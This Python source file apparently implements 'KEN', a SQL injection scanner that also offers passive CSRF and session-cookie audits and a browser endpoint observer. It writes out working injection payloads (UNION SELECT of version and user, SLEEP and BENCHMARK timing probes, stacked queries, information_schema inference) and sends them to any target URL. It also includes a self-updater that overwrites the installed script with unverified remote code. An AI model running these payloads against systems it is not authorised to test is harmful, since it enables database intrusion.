#!/usr/bin/env python3
"""KEN: a lightweight SQL injection scanner.

Usage:
  python3 ken.py "https://example.com/search?id=1"
  python3 ken.py "https://example.com/search?id=1" --techniques boolean,union,error,sleep
  python3 ken.py "https://example.com/search?id=1" --jobs 3
"""

from __future__ import annotations

import argparse
import importlib
from html.parser import HTMLParser
import json
import os
import shutil
import signal
import subprocess
import sys
import tempfile
import time
import urllib.parse
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Iterable

STOP = False
KEN_VERSION = "1.0.0"
REMOTE_REPO = "https://codeberg.org/al-bert0/VEN.git"
REMOTE_KEN_VERSION_URL = "https://codeberg.org/al-bert0/VEN/raw/branch/main/KEN_VERSION"
try:
    with open(os.path.join(os.path.dirname(os.path.realpath(__file__)), "KEN_VERSION"), encoding="utf-8") as version_file:
        KEN_VERSION = version_file.read().strip() or KEN_VERSION
except OSError:
    pass

TECHNIQUES = {
    "boolean": "boolean-based blind check",
    "error": "error-based SQL injection",
    "union": "UNION-based SQL injection",
    "time": "time-based blind check",
    "sleep": "sleep-based boolean injection",
    "stacked": "stacked query injection",
    "inference": "inference-based injection",
}

DEFAULT_TECHNIQUES = ["boolean", "error", "union", "time", "sleep", "inference"]
ALL_TECHNIQUES = list(TECHNIQUES.keys())
SQL_ERROR_MARKERS = (
    "sql syntax error",
    "sqlstate[",
    "mysql server version",
    "mysql_fetch_",
    "sqlite error",
    "sqlite3.operationalerror",
    "postgresql error",
    "pg_query()",
    "ora-",
    "oracle error",
    "unclosed quotation mark after the character string",
    "syntax error at or near",
)


class KenError(Exception):
    pass


def _fetch_remote_version() -> str | None:
    try:
        with urllib.request.urlopen(REMOTE_KEN_VERSION_URL, timeout=10) as response:
            version = response.read().decode("utf-8", "ignore").strip()
            return version or None
    except Exception:
        return None


def _same_file(first: str, second: str) -> bool:
    try:
        with open(first, "rb") as first_file, open(second, "rb") as second_file:
            return first_file.read() == second_file.read()
    except OSError:
        return False


def handle_update() -> int:
    remote = _fetch_remote_version()
    if remote is None:
        print("Could not retrieve KEN's remote version. Check your network connection.", file=sys.stderr)
        return 1

    target = os.path.realpath(sys.argv[0])
    target_dir = os.path.dirname(target)
    if os.path.isdir(os.path.join(target_dir, "man")):
        man_target = os.path.join(target_dir, "man", "ken.1")
    else:
        prefix = os.path.dirname(target_dir)
        man_target = os.path.join(prefix, "share", "man", "man1", "ken.1")
    temp_dir = tempfile.mkdtemp(prefix="ken-update-")
    try:
        subprocess.run(
            ["git", "clone", "--depth", "1", REMOTE_REPO, temp_dir],
            check=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        sources = [
            os.path.join(temp_dir, "ken.py"),
            os.path.join(temp_dir, "KEN_VERSION"),
            os.path.join(temp_dir, "man", "ken.1"),
        ]
        if not all(os.path.isfile(source) for source in sources):
            raise KenError("the remote checkout is missing KEN update files")
        targets = [target, os.path.join(target_dir, "KEN_VERSION"), man_target]
        if all(_same_file(source, destination) for source, destination in zip(sources, targets)):
            print(f"ken is up to date (version {KEN_VERSION})")
            return 0
        man_dir = os.path.dirname(man_target)
        writable = all(os.access(os.path.dirname(path), os.W_OK) for path in targets)
        if writable:
            os.makedirs(man_dir, exist_ok=True)
            for source, destination in zip(sources, targets):
                shutil.copy2(source, destination)
            os.chmod(target, 0o755)
        else:
            subprocess.run(["sudo", "install", "-d", man_dir], check=True)
            for source, destination in zip(sources, targets):
                subprocess.run(["sudo", "cp", source, destination], check=True)
            subprocess.run(["sudo", "chmod", "755", target], check=True)
        if remote == KEN_VERSION:
            print(f"ken updated with latest patches (version remains {KEN_VERSION})")
        else:
            print(f"ken updated to version {remote}")
        return 0
    except Exception as exc:
        print(f"KEN update failed: {exc}", file=sys.stderr)
        return 1
    finally:
        shutil.rmtree(temp_dir, ignore_errors=True)


def _stop_handler(signum, frame):
    global STOP
    STOP = True
    print("\n[CTRL+C] stopping KEN ...")


signal.signal(signal.SIGINT, _stop_handler)


def _http_request(url: str, method: str = "GET", body: str | None = None, headers: dict[str, str] | None = None, cookies: dict[str, str] | None = None, timeout: float = 5.0) -> tuple[int, str, str]:
    headers = {"User-Agent": "KEN/1.0", **(headers or {})}
    cookie_header = ""
    if cookies:
        cookie_header = "; ".join(f"{k}={v}" for k, v in cookies.items())
        headers.setdefault("Cookie", cookie_header)
    data = None
    if body is not None and body != "":
        data = body.encode("utf-8")
    req = urllib.request.Request(url, data=data, headers=headers, method=method.upper())
    try:
        with urllib.request.urlopen(req, timeout=timeout) as rsp:
            body_text = rsp.read().decode("utf-8", "replace")
            return rsp.getcode(), rsp.headers.get_content_type(), body_text
    except urllib.error.HTTPError as exc:
        body_text = exc.read().decode("utf-8", "replace")
        return exc.code, exc.headers.get_content_type(), body_text
    except Exception as exc:
        return 0, "error", str(exc)


class _CsrfPageParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.forms: list[dict] = []
        self.scripts: list[str] = []
        self._current_form: dict | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        values = {key.lower(): value or "" for key, value in attrs}
        if tag.lower() == "form":
            self._current_form = {
                "action": values.get("action", ""),
                "method": values.get("method", "GET").upper(),
                "fields": [],
            }
        elif tag.lower() == "input" and self._current_form is not None:
            self._current_form["fields"].append({
                "name": values.get("name", ""),
                "type": values.get("type", "text").lower(),
            })
        elif tag.lower() == "script" and values.get("src"):
            self.scripts.append(values["src"])

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "form" and self._current_form is not None:
            self.forms.append(self._current_form)
            self._current_form = None


def _csrf_fetch(url: str, headers: dict[str, str] | None, cookies: dict[str, str] | None, timeout: float):
    request_headers = {"User-Agent": "KEN/1.0 CSRF audit", **(headers or {})}
    if cookies:
        request_headers.setdefault("Cookie", "; ".join(f"{name}={value}" for name, value in cookies.items()))
    request = urllib.request.Request(url, headers=request_headers, method="GET")
    try:
        response = urllib.request.urlopen(request, timeout=timeout)
    except urllib.error.HTTPError as exc:
        response = exc
    except Exception as exc:
        return 0, {}, "", str(exc)
    with response:
        response_headers = {
            key.lower(): response.headers.get_all(key, [])
            for key in response.headers.keys()
        }
        body = response.read(1_000_000).decode("utf-8", "replace")
        return response.code, response_headers, body, None


def audit_csrf(url: str, headers: dict[str, str] | None = None, cookies: dict[str, str] | None = None, timeout: float = 8.0) -> dict:
    url = _normalize_url(url)
    status_code, response_headers, body, error = _csrf_fetch(url, headers, cookies, timeout)
    if error:
        return {"status": "error", "url": url, "findings": [error], "forms": []}

    parser = _CsrfPageParser()
    parser.feed(body)
    set_cookie_headers = response_headers.get("set-cookie", [])
    cookie_names = [header.split("=", 1)[0].strip().lower() for header in set_cookie_headers if "=" in header]
    supplied_cookie_names = [name.lower() for name in (cookies or {})]
    session_cookie_names = sorted({
        name for name in cookie_names + supplied_cookie_names
        if any(marker in name for marker in ("session", "auth", "access", "refresh", "token"))
    })
    session_cookie_present = any(
        any(marker in name for marker in ("session", "auth", "access", "refresh", "token"))
        for name in cookie_names + supplied_cookie_names
    )
    cookie_details = []
    for raw_header in set_cookie_headers:
        parts = [part.strip() for part in raw_header.split(";")]
        name = parts[0].split("=", 1)[0].strip() if parts else ""
        attributes = {part.split("=", 1)[0].strip().lower(): part.split("=", 1)[1].strip() if "=" in part else True for part in parts[1:]}
        cookie_details.append({
            "name": name,
            "secure": "secure" in attributes,
            "httponly": "httponly" in attributes,
            "samesite": attributes.get("samesite"),
        })

    same_origin_scripts = []
    page_origin = urllib.parse.urlsplit(url)
    for script in parser.scripts[:12]:
        script_url = urllib.parse.urljoin(url, script)
        script_origin = urllib.parse.urlsplit(script_url)
        if (script_origin.scheme, script_origin.netloc) != (page_origin.scheme, page_origin.netloc):
            continue
        _, _, script_body, script_error = _csrf_fetch(script_url, headers, cookies, min(timeout, 5.0))
        if not script_error:
            same_origin_scripts.append(script_body)

    script_text = "\n".join(same_origin_scripts).lower()
    uses_bearer_auth = "authorization" in script_text and "bearer " in script_text and "localstorage" in script_text
    findings = []
    state_changing_methods = {"POST", "PUT", "PATCH", "DELETE"}
    token_names = ("csrf", "xsrf", "authenticity", "requestverification", "_token", "nonce")

    for index, form in enumerate(parser.forms, 1):
        has_token = any(
            field["type"] == "hidden" and any(token in field["name"].lower() for token in token_names)
            for field in form["fields"]
        )
        if form["method"] in state_changing_methods and not has_token:
            if session_cookie_present:
                findings.append(f"Potential CSRF risk: form {index} uses {form['method']} without a hidden CSRF token while session-like cookies are present.")
            else:
                findings.append(f"Form {index} uses {form['method']} without a detectable hidden CSRF token; no session cookie was observed, so impact is inconclusive.")

    for name, raw_header in zip(cookie_names, set_cookie_headers):
        lower_header = raw_header.lower()
        if any(marker in name for marker in ("session", "auth", "access", "refresh", "token")):
            if "secure" not in lower_header:
                findings.append(f"Review cookie {name!r}: Secure was not observed.")
            if "httponly" not in lower_header:
                findings.append(f"Review cookie {name!r}: HttpOnly was not observed.")
            if "samesite=none" in lower_header and "secure" not in lower_header:
                findings.append(f"Potential CSRF risk: cookie {name!r} has SameSite=None without Secure.")
            elif "samesite=" not in lower_header:
                findings.append(f"Review cookie {name!r}: no explicit SameSite attribute was observed.")

    if uses_bearer_auth and not session_cookie_present:
        findings.append("The page's same-origin scripts appear to store a Bearer token in localStorage and send it explicitly; browser cross-site form submissions do not automatically attach this Authorization header.")
    if not parser.forms:
        findings.append("No HTML forms were present in the fetched page. JavaScript-driven actions may require a separate authenticated browser/API review.")
    if not findings:
        findings.append("No obvious CSRF indicators were found in the fetched HTML, forms, cookies, and same-origin scripts.")

    return {
        "status": "potential" if any(item.startswith("Potential CSRF risk:") for item in findings) else "review",
        "url": url,
        "http_status": status_code,
        "forms": parser.forms,
        "cookies": cookie_details,
        "session_cookie_names": session_cookie_names,
        "bearer_auth": uses_bearer_auth,
        "findings": findings,
    }


def audit_auth_session(url: str, headers: dict[str, str] | None = None, cookies: dict[str, str] | None = None, timeout: float = 8.0) -> dict:
    report = audit_csrf(url, headers=headers, cookies=cookies, timeout=timeout)
    forms = report.get("forms", [])
    report["password_forms"] = sum(
        any(field.get("type") == "password" for field in form.get("fields", []))
        for form in forms
    )
    report["auth_summary"] = {
        "password_forms": report["password_forms"],
        "session_cookie_names": report.get("session_cookie_names", []),
        "cookie_attributes": report.get("cookies", []),
        "bearer_token_in_client_script": report.get("bearer_auth", False),
        "http_status": report.get("http_status"),
    }
    return report


def _safe_browser_url(url: str) -> str:
    parsed = urllib.parse.urlsplit(url)
    if parsed.username or parsed.password:
        host = parsed.hostname or ""
        if parsed.port:
            host = f"{host}:{parsed.port}"
        parsed = parsed._replace(netloc=host)
    query_names = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    safe_query = urllib.parse.urlencode([(name, "REDACTED") for name, _ in query_names])
    return urllib.parse.urlunsplit(parsed._replace(query=safe_query, fragment=""))


def run_browser(url: str) -> None:
    url = _normalize_url(url)
    try:
        sync_playwright = importlib.import_module("playwright.sync_api").sync_playwright
    except (ImportError, ModuleNotFoundError) as exc:
        raise KenError("browser mode requires Playwright; install with 'python3 -m pip install playwright' then 'python3 -m playwright install chromium'") from exc

    print("KEN browser: manual interaction only; requests, cookies, and bodies are not printed.")
    print("Browser stays open until you close it or press Ctrl+C here.")
    seen_endpoints: set[tuple[str, str]] = set()
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(headless=False)
        context = browser.new_context()

        def attach_page(page):
            def on_navigation(frame):
                if frame == page.main_frame:
                    print(f"[page] {_safe_browser_url(frame.url)}")

            def on_request(request):
                if request.resource_type not in {"xhr", "fetch"}:
                    return
                key = (request.method, _safe_browser_url(request.url))
                if key not in seen_endpoints:
                    seen_endpoints.add(key)
                    print(f"[request] {key[0]} {key[1]}")

            def on_response(response):
                request = response.request
                if request.resource_type in {"xhr", "fetch"}:
                    print(f"[response] {response.status} {request.method} {_safe_browser_url(request.url)}")

            page.on("framenavigated", on_navigation)
            page.on("request", on_request)
            page.on("response", on_response)

        context.on("page", attach_page)
        page = context.new_page()
        attach_page(page)
        try:
            response = page.goto(url, wait_until="domcontentloaded", timeout=30_000)
            if response is not None:
                print(f"[page-status] {response.status}")
            page.wait_for_event("close")
        finally:
            context.close()
            browser.close()


def _normalize_url(url: str) -> str:
    parsed = urllib.parse.urlsplit(url)
    if not parsed.scheme or not parsed.netloc:
        raise KenError(f"invalid URL: {url}")
    return url


def _guess_headers(headers: dict[str, str] | None = None) -> dict[str, str]:
    base = {"User-Agent": "KEN/2.0 (+sqlmap-inspired scanner)"}
    if headers:
        base.update(headers)
    return base


def _normalized_text(value: str | None) -> str:
    if value is None:
        return ""
    return " ".join(value.lower().split())


def _response_differs(baseline: str | None, candidate: str | None) -> bool:
    baseline_norm = _normalized_text(baseline)
    candidate_norm = _normalized_text(candidate)
    if not baseline_norm or not candidate_norm:
        return False
    if baseline_norm == candidate_norm:
        return False
    if len(baseline_norm) < 8 or len(candidate_norm) < 8:
        return baseline_norm != candidate_norm
    diff_ratio = abs(len(candidate_norm) - len(baseline_norm)) / max(len(baseline_norm), 1)
    return diff_ratio > 0.15 or baseline_norm not in candidate_norm and candidate_norm not in baseline_norm


def _new_database_error(baseline: str | None, candidate: str | None) -> bool:
    baseline_lower = (baseline or "").lower()
    candidate_lower = (candidate or "").lower()
    return any(marker in candidate_lower and marker not in baseline_lower for marker in SQL_ERROR_MARKERS)


def _make_payloads(base_url: str, technique: str, method: str = "GET", data: str | None = None, headers: dict[str, str] | None = None, cookies: dict[str, str] | None = None, json_body: str | None = None, parameter: str | None = None, path_parameter: str | None = None):
    parsed = urllib.parse.urlsplit(base_url)
    query = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    form_params = urllib.parse.parse_qsl(data, keep_blank_values=True) if data else []
    json_params = None
    if json_body is not None:
        try:
            json_params = json.loads(json_body)
        except json.JSONDecodeError as exc:
            raise KenError(f"invalid JSON body: {exc}") from exc
        if not isinstance(json_params, dict) or not json_params:
            raise KenError("JSON body must be a non-empty object")

    path_index = None
    path_segments = [urllib.parse.unquote(segment) for segment in parsed.path.split("/")]
    if path_parameter is not None:
        try:
            path_index = path_segments.index(path_parameter)
        except ValueError as exc:
            raise KenError(f"path parameter value {path_parameter!r} is not present in the URL") from exc
        original = path_parameter
    elif method.upper() == "POST" and json_params is not None:
        parameter = parameter or next(iter(json_params))
        if parameter not in json_params:
            raise KenError(f"parameter {parameter!r} is not present in the JSON body")
        original = str(json_params[parameter])
    elif method.upper() == "POST" and form_params:
        index = next((i for i, pair in enumerate(form_params) if pair[0] == parameter), 0) if parameter else 0
        if parameter and not any(name == parameter for name, _ in form_params):
            raise KenError(f"parameter {parameter!r} is not present in the form body")
        parameter = form_params[index][0]
        original = form_params[index][1]
    elif query:
        index = next((i for i, pair in enumerate(query) if pair[0] == parameter), 0) if parameter else 0
        if parameter and not any(name == parameter for name, _ in query):
            raise KenError(f"parameter {parameter!r} is not present in the URL")
        parameter = query[index][0]
        original = query[index][1]
    else:
        parameter = parameter or "id"
        original = "1"
    payloads = []

    if technique == "boolean":
        payloads = [
            f"{original} OR 1=1",
            f"{original} OR 1=2",
            f"{original} AND 1=1",
            f"{original} AND 1=2",
            f"{original} OR TRUE",
            f"{original} AND TRUE",
        ]
    elif technique == "error":
        payloads = [
            f"{original} OR 1=1--",
            f"{original} UNION SELECT NULL--",
            f"{original}' OR '1'='1",
            f"{original}' AND '1'='1",
            f"{original} OR 1=1#",
            f"{original} UNION ALL SELECT NULL--",
        ]
    elif technique == "union":
        payloads = [
            f"{original} UNION SELECT NULL,NULL--",
            f"{original} UNION SELECT version(),database()--",
            f"{original} UNION ALL SELECT NULL,NULL--",
            f"{original} UNION SELECT user(),current_user()--",
            f"{original} UNION SELECT @@version,NULL--",
        ]
    elif technique == "time":
        payloads = [
            f"{original} AND SLEEP(3)",
            f"{original} OR SLEEP(3)",
            f"{original} WAITFOR DELAY '00:00:03'",
            f"{original} AND IF(1=1,SLEEP(3),0)",
            f"{original} OR IF(1=1,SLEEP(3),0)",
        ]
    elif technique == "sleep":
        payloads = [
            f"{original} OR 1=BENCHMARK(2000000,MD5(1))",
            f"{original} OR sleep(3)",
            f"{original} AND sleep(3)",
            f"{original} OR pg_sleep(3)",
            f"{original} AND dbms_lock.sleep(3)",
        ]
    elif technique == "stacked":
        payloads = [
            f"{original}; SELECT 1--",
            f"{original}; SELECT SLEEP(2)--",
        ]
    elif technique == "inference":
        payloads = [
            f"{original} AND ASCII(SUBSTRING(database(),1,1))>64",
            f"{original} AND (SELECT COUNT(*) FROM information_schema.tables)>0",
            f"{original} AND LENGTH(database())>0",
            f"{original} AND SUBSTRING(@@version,1,1)='M'",
            f"{original} AND LEN(user())>0",
        ]
    else:
        payloads = [original]

    results = []
    for payload in payloads:
        if path_index is not None:
            changed_path = list(path_segments)
            changed_path[path_index] = payload
            encoded_path = "/".join(urllib.parse.quote(segment, safe="") for segment in changed_path)
            results.append({"url": urllib.parse.urlunsplit(parsed._replace(path=encoded_path)), "data": None, "headers": headers, "cookies": cookies})
            continue

        if method.upper() == "POST":
            if json_params is not None:
                body_params = dict(json_params)
                body_params[parameter] = payload
                encoded = json.dumps(body_params, separators=(",", ":"))
                request_headers = {**(headers or {}), "Content-Type": "application/json"}
            elif form_params:
                params = list(form_params)
                index = next(i for i, pair in enumerate(params) if pair[0] == parameter)
                params[index] = (parameter, payload)
                encoded = urllib.parse.urlencode(params, doseq=True)
                request_headers = headers
            else:
                encoded = urllib.parse.urlencode([(parameter, payload)])
                request_headers = headers
            results.append({"url": base_url, "data": encoded, "headers": request_headers, "cookies": cookies})
            continue

        q = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        if q and parameter:
            index = next(i for i, pair in enumerate(q) if pair[0] == parameter)
            q[index] = (parameter, payload)
        else:
            q = [(parameter or "id", payload)]
        new_query = urllib.parse.urlencode(q, doseq=True)
        results.append({"url": urllib.parse.urlunsplit(parsed._replace(query=new_query)), "data": None, "headers": headers, "cookies": cookies})
    return results


def _probe(url: str, technique: str, timeout: float, method: str = "GET", post_data: str | None = None, headers: dict[str, str] | None = None, cookies: dict[str, str] | None = None, json_body: str | None = None, parameter: str | None = None, path_parameter: str | None = None) -> dict:
    start = time.perf_counter()
    responses = []
    headers = _guess_headers(headers)
    cookies = cookies or {}
    baseline_request_body = json_body if json_body is not None else post_data
    if json_body is not None:
        headers = {**headers, "Content-Type": "application/json"}
    baseline_code, _, baseline_body = _http_request(url, method=method, body=baseline_request_body, headers=headers, cookies=cookies, timeout=timeout)
    baseline_signal = _normalized_text(baseline_body)
    boolean_pair = None
    boolean_index = 0

    for variant in _make_payloads(url, technique, method=method, data=post_data, headers=headers, cookies=cookies, json_body=json_body, parameter=parameter, path_parameter=path_parameter):
        if STOP:
            return {"name": technique, "status": "stopped", "time": time.perf_counter() - start, "url": variant["url"], "detail": "user interrupted"}
        code, ctype, body = _http_request(variant["url"], method=method, body=variant["data"], headers=variant["headers"], cookies=variant["cookies"], timeout=timeout)
        responses.append({"url": variant["url"], "code": code, "content_type": ctype, "body": body, "data": variant["data"]})

        signal = None
        lower = body.lower()
        if technique in {"boolean", "inference", "error"} and _new_database_error(baseline_body, body):
            signal = "error"
        elif technique == "boolean":
            if boolean_index % 2 == 0:
                boolean_pair = (code, body)
            elif boolean_pair is not None and (boolean_pair[0] != code or _response_differs(boolean_pair[1], body)):
                signal = "differential"
            boolean_index += 1
        elif technique == "inference" and (_response_differs(baseline_body, body) or baseline_code != code):
            signal = "differential"
        elif technique == "union" and any(token in lower for token in ("union", "version()", "database()", "information_schema")):
            signal = "union"
        elif technique == "union" and _response_differs(baseline_body, body):
            signal = "differential"
        elif technique in {"sleep", "time"} and ("sleep(" in str(variant["data"] or variant["url"]) or "WAITFOR" in str(variant["data"] or variant["url"])):
            if body and time.perf_counter() - start >= 2:
                signal = "timing"
        elif technique == "stacked" and any(token in lower for token in ("drop", "update", "show tables", "table", "pwned")):
            signal = "stacked"
        elif technique == "stacked" and _response_differs(baseline_body, body):
            signal = "differential"

        if technique != "boolean" and signal == "differential" and baseline_signal and baseline_signal == _normalized_text(body):
            signal = None

        if signal:
            elapsed = time.perf_counter() - start
            return {
                "name": technique,
                "status": "potential",
                "time": elapsed,
                "url": variant["url"],
                "detail": signal,
                "responses": responses,
            }

    elapsed = time.perf_counter() - start
    return {"name": technique, "status": "not_found", "time": elapsed, "url": url, "detail": "no clear signal", "responses": responses}


def scan_url(url: str, techniques: Iterable[str] | None = None, timeout: float = 5.0, jobs: int = 1, method: str = "GET", data: str | None = None, headers: dict[str, str] | None = None, cookies: dict[str, str] | None = None, json_body: str | None = None, parameter: str | None = None, path_parameter: str | None = None) -> list[dict]:
    url = _normalize_url(url)
    names = list(techniques) if techniques else DEFAULT_TECHNIQUES
    findings = []

    if jobs > 1:
        with ThreadPoolExecutor(max_workers=min(jobs, len(names))) as pool:
            futures = {pool.submit(_probe, url, name, timeout, method, data, headers, cookies, json_body, parameter, path_parameter): name for name in names}
            for future in as_completed(futures):
                if STOP:
                    break
                result = future.result()
                findings.append(result)
                print(f"[{result['name']}] status={result['status']} time={result['time']:.2f}s detail={result['detail']}")
                if result["status"] == "potential":
                    print(f"VULNERABLE to {result['name']} SQL injection technique.")
                    print(f"  payload: {result.get('url')}")
    else:
        for name in names:
            if STOP:
                break
            result = _probe(url, name, timeout, method, data, headers, cookies, json_body, parameter, path_parameter)
            findings.append(result)
            print(f"[{result['name']}] status={result['status']} time={result['time']:.2f}s detail={result['detail']}")
            if result["status"] == "potential":
                print(f"VULNERABLE to {result['name']} SQL injection technique.")
                print(f"  target: {result.get('url')}")
                print(f"  elapsed: {result['time']:.2f}s")

    return findings


def ken_console() -> None:
    current = {
        "url": "",
        "method": "GET",
        "data": None,
        "json": None,
        "parameter": None,
        "path_parameter": None,
        "headers": {},
        "cookies": {},
        "techniques": DEFAULT_TECHNIQUES,
        "timeout": 5.0,
    }
    print("KEN Console")
    print("Type 'help' for commands, 'scan' to run checks, or 'exit' to quit.")
    while True:
        try:
            cmd = input("ken> ").strip()
        except EOFError:
            print("\nExiting KEN console.")
            return
        except KeyboardInterrupt:
            print("\nKeyboard interrupt. Exiting KEN console.")
            return

        if not cmd:
            continue
        if cmd.lower() in {"exit", "quit"}:
            print("Leaving KEN console.")
            return
        if cmd.lower() == "clear headers":
            current["headers"] = {}
            print("Cleared headers.")
            continue
        if cmd.lower() == "clear cookies":
            current["cookies"] = {}
            print("Cleared cookies.")
            continue
        if cmd.lower() == "help":
            print("Commands:")
            print("  set url <url>")
            print("  set method <GET|POST>")
            print("  set data <key=value&...>")
            print('  set json <JSON object, e.g. {"username":"test"}>')
            print("  set param <field name>")
            print("  set pathparam <existing path segment>")
            print("  set techniques <comma,list>")
            print("  add header <Name:Value>")
            print("  add cookie <Name=Value>")
            print("  clear headers")
            print("  clear cookies")
            print("  show config")
            print("  scan")
            print("  scan <url>")
            print("  list")
            print("  help")
            print("  exit / quit")
            continue
        if cmd.lower() == "list":
            print("Techniques:", ", ".join(TECHNIQUES))
            print("All:", ", ".join(ALL_TECHNIQUES))
            continue
        if cmd.lower() == "show config":
            print(json.dumps(current, indent=2, default=str))
            continue
        if cmd.lower().startswith("set "):
            parts = cmd.split(maxsplit=2)
            if len(parts) < 3:
                print("Usage: set <field> <value>")
                continue
            field, value = parts[1], parts[2]
            if field == "url":
                current["url"] = value
            elif field == "method":
                current["method"] = value.upper()
            elif field == "data":
                current["data"] = value
            elif field == "json":
                current["json"] = value
            elif field == "param":
                current["parameter"] = value
            elif field == "pathparam":
                current["path_parameter"] = value
            elif field == "techniques":
                if value.strip().lower() in {"all", "*"}:
                    current["techniques"] = ALL_TECHNIQUES
                else:
                    current["techniques"] = [t.strip() for t in value.split(",") if t.strip()]
            else:
                print(f"Unknown field: {field}")
            print(f"Updated {field} = {value}")
            continue
        if cmd.lower().startswith("add "):
            parts = cmd.split(maxsplit=2)
            if len(parts) < 3:
                print("Usage: add header <Name:Value> or add cookie <Name=Value>")
                continue
            kind, value = parts[1], parts[2]
            if kind == "header":
                name, _, header_value = value.partition(":")
                current["headers"][name.strip()] = header_value.strip()
                print(f"Header set: {name.strip()}={header_value.strip()}")
            elif kind == "cookie":
                name, _, cookie_value = value.partition("=")
                current["cookies"][name.strip()] = cookie_value.strip()
                print(f"Cookie set: {name.strip()}={cookie_value.strip()}")
            else:
                print("Use 'add header' or 'add cookie'.")
            continue
        if cmd.lower() == "scan":
            if not current["url"]:
                print("No target URL set. Use 'set url <url>' first.")
                continue
            try:
                scan_url(current["url"], techniques=current["techniques"], timeout=current["timeout"], method=current["method"], data=current["data"], headers=current["headers"], cookies=current["cookies"], json_body=current["json"], parameter=current["parameter"], path_parameter=current["path_parameter"])
            except Exception as exc:
                print(f"scan error: {exc}")
            continue
        if cmd.lower().startswith("scan "):
            target = cmd.split(maxsplit=1)[1]
            try:
                scan_url(target, techniques=current["techniques"], timeout=current["timeout"], method=current["method"], data=current["data"], headers=current["headers"], cookies=current["cookies"], json_body=current["json"], parameter=current["parameter"], path_parameter=current["path_parameter"])
            except Exception as exc:
                print(f"scan error: {exc}")
            continue
        print("Unknown command. Type 'help'.")


def main():
    parser = argparse.ArgumentParser(prog="ken", description="KEN: SQL injection scanner")
    parser.add_argument("--version", action="version", version=f"ken {KEN_VERSION}")
    parser.add_argument("-U", "--update", action="store_true", help="Update KEN from Codeberg")
    parser.add_argument("url", nargs="?", help="Target URL to test")
    parser.add_argument("--techniques", default=",".join(DEFAULT_TECHNIQUES), help="Comma-separated list of techniques")
    parser.add_argument("--jobs", type=int, default=1, help="Parallel probes to run")
    parser.add_argument("--timeout", type=float, default=5.0, help="Per-request timeout in seconds")
    parser.add_argument("--all", action="store_true", help="Run every available SQLi technique")
    parser.add_argument("--list-techniques", action="store_true", help="List SQLi techniques and exit")
    parser.add_argument("--csrf", action="store_true", help="Passively audit a page for CSRF indicators (GET only)")
    parser.add_argument("--auth-audit", action="store_true", help="Passively inspect login forms and session/auth indicators")
    parser.add_argument("--browser", action="store_true", help="Open interactive Playwright Chromium and observe endpoints")
    parser.add_argument("--method", default="GET", help="HTTP method to use: GET or POST")
    parser.add_argument("--data", default=None, help="POST form data, e.g. id=1&user=admin")
    parser.add_argument("--json", dest="json_body", default=None, help="POST JSON object body, e.g. '{\"username\":\"test\"}'")
    parser.add_argument("--param", default=None, help="Specific query/form/JSON field to test")
    parser.add_argument("--path-param", default=None, help="Existing URL path segment to test, e.g. 1 in /api/courses/1/")
    parser.add_argument("--cookie", default=None, help="Cookie header value, e.g. session=abc")
    parser.add_argument("--header", action="append", default=[], help="Extra HTTP header, e.g. Authorization: Bearer token")
    args = parser.parse_args()

    if args.update or args.url == "update":
        raise SystemExit(handle_update())

    if args.list_techniques:
        print("Available SQLi techniques:")
        for name, description in TECHNIQUES.items():
            print(f"  - {name}: {description}")
        return

    if not args.url:
        parser.print_help()
        return

    if args.all:
        techniques = ALL_TECHNIQUES
    else:
        techniques = [t.strip() for t in args.techniques.split(",") if t.strip()]
    unknown = [t for t in techniques if t not in TECHNIQUES]
    if unknown:
        raise KenError(f"unknown SQLi techniques: {unknown}. Known: {', '.join(TECHNIQUES)}")
    if args.jobs < 1:
        raise KenError("--jobs must be 1 or greater")
    if args.timeout <= 0:
        raise KenError("--timeout must be greater than zero")
    if args.json_body is not None and args.data is not None:
        raise KenError("use either --json or --data, not both")
    if args.json_body is not None and args.method.upper() != "POST":
        raise KenError("--json requires --method POST")
    if args.json_body is not None:
        try:
            json_value = json.loads(args.json_body)
        except json.JSONDecodeError as exc:
            raise KenError(f"invalid JSON body: {exc}") from exc
        if not isinstance(json_value, dict) or not json_value:
            raise KenError("--json requires a non-empty JSON object")
    if sum((args.csrf, args.auth_audit, args.browser)) > 1:
        raise KenError("choose only one of --csrf, --auth-audit, or --browser")

    headers = {}
    for item in args.header:
        name, _, value = item.partition(":")
        if name and value:
            headers[name.strip()] = value.strip()

    cookies = {}
    if args.cookie:
        for chunk in args.cookie.split(";"):
            if "=" in chunk:
                name, value = chunk.split("=", 1)
                cookies[name.strip()] = value.strip()

    if args.csrf:
        report = audit_csrf(args.url, headers=headers, cookies=cookies, timeout=args.timeout)
        print(f"KEN passive CSRF audit: {report['url']}")
        print(f"HTTP status: {report.get('http_status', 'unavailable')}; forms: {len(report.get('forms', []))}; session-like cookies: {', '.join(report.get('session_cookie_names', [])) or 'none observed'}")
        for finding in report["findings"]:
            print(f"[{report['status']}] {finding}")
        print("No state-changing requests were sent. Review authenticated JavaScript/API actions separately.")
        return

    if args.auth_audit:
        report = audit_auth_session(args.url, headers=headers, cookies=cookies, timeout=args.timeout)
        summary = report["auth_summary"]
        print(f"KEN passive authentication/session audit: {report['url']}")
        print(f"HTTP status: {summary['http_status'] or 'unavailable'}; password forms: {summary['password_forms']}; session-like cookies: {', '.join(summary['session_cookie_names']) or 'none observed'}")
        for cookie in summary["cookie_attributes"]:
            print(f"cookie {cookie['name']}: Secure={cookie['secure']} HttpOnly={cookie['httponly']} SameSite={cookie['samesite'] or 'unspecified'}")
        print(f"Client-side Bearer auth pattern: {'observed' if summary['bearer_token_in_client_script'] else 'not observed'}")
        for finding in report["findings"]:
            print(f"[{report['status']}] {finding}")
        print("No credentials were submitted. Findings are indicators, not a full auth security assessment.")
        return

    if args.browser:
        run_browser(args.url)
        return

    print(f"KEN starting scan on {args.url}")
    print(f"Techniques: {', '.join(techniques)}")
    print("Press Ctrl+C to stop early.\n")
    scan_url(args.url, techniques=techniques, timeout=args.timeout, jobs=args.jobs, method=args.method, data=args.data, headers=headers, cookies=cookies, json_body=args.json_body, parameter=args.param, path_parameter=args.path_param)
    print("\nKEN scanning finished.")


